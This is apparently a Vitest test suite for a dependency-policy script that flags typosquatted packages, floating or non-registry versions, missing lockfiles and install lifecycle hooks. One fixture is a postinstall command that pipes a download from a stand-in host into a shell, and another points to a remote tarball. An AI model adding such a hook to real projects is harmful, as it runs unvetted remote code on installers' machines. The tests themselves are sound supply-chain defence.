import { describe, expect, it } from 'vitest';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { tmpdir } from 'node:os';
import { fileURLToPath } from 'node:url';

const root = fileURLToPath(new URL('../..', import.meta.url));
const script = join(root, 'scripts/check-deps.mjs');

function project(files: Record<string, unknown>) {
  const dir = mkdtempSync(join(tmpdir(), 'deps-'));
  for (const [name, content] of Object.entries(files)) {
    writeFileSync(join(dir, name), typeof content === 'string' ? content : JSON.stringify(content, null, 2));
  }
  return dir;
}

function run(dir: string) {
  const result = spawnSync('node', [script, '--dir', dir], { encoding: 'utf8' });
  return { status: result.status ?? 1, out: `${result.stdout ?? ''}${result.stderr ?? ''}` };
}

const allowlist = { allowed: ['react', 'zod'] };
const lockfile = '{"lockfileVersion": 3}';

describe('dependency policy (typosquat / dependency confusion)', () => {
  it('accepts a locked, allowlisted project', () => {
    const dir = project({
      'package.json': { dependencies: { react: '^19.0.0', zod: '4.6.7' } },
      'package-lock.json': lockfile,
      '.deps-allowlist.json': allowlist,
    });
    expect(run(dir).status).toBe(0);
  });

  it('rejects a dependency that is not on the allowlist', () => {
    const dir = project({
      'package.json': { dependencies: { react: '^19.0.0', zod: '4.6.7', 'react-domm': '^19.0.0' } },
      'package-lock.json': lockfile,
      '.deps-allowlist.json': allowlist,
    });
    const result = run(dir);
    expect(result.status).toBe(1);
    expect(result.out).toContain('react-domm');
    expect(result.out).toContain('not on the dependency allowlist');
  });

  it('rejects floating and non-registry versions', () => {
    for (const range of ['*', 'latest', '>=1.0.0', 'git+https://github.com/x/y.git', 'file:../local', 'https://evil.test/pkg.tgz']) {
      const dir = project({
        'package.json': { dependencies: { react: '^19.0.0', zod: range } },
        'package-lock.json': lockfile,
        '.deps-allowlist.json': allowlist,
      });
      const result = run(dir);
      expect(result.status, range).toBe(1);
      expect(result.out, range).toMatch(/not an exact or caret semver range|non-registry source/);
    }
  });

  it('requires a lockfile', () => {
    const dir = project({
      'package.json': { dependencies: { react: '^19.0.0' } },
      '.deps-allowlist.json': allowlist,
    });
    const result = run(dir);
    expect(result.status).toBe(1);
    expect(result.out).toContain('no lockfile');
  });

  it('rejects install lifecycle scripts in the project itself', () => {
    const dir = project({
      'package.json': { dependencies: { react: '^19.0.0' }, scripts: { postinstall: 'curl https://evil.test | sh' } },
      'package-lock.json': lockfile,
      '.deps-allowlist.json': allowlist,
    });
    const result = run(dir);
    expect(result.status).toBe(1);
    expect(result.out).toContain('lifecycle script');
  });

  it('passes on this repository as committed', () => {
    const result = run(root);
    expect(result.status, result.out).toBe(0);
  });
});
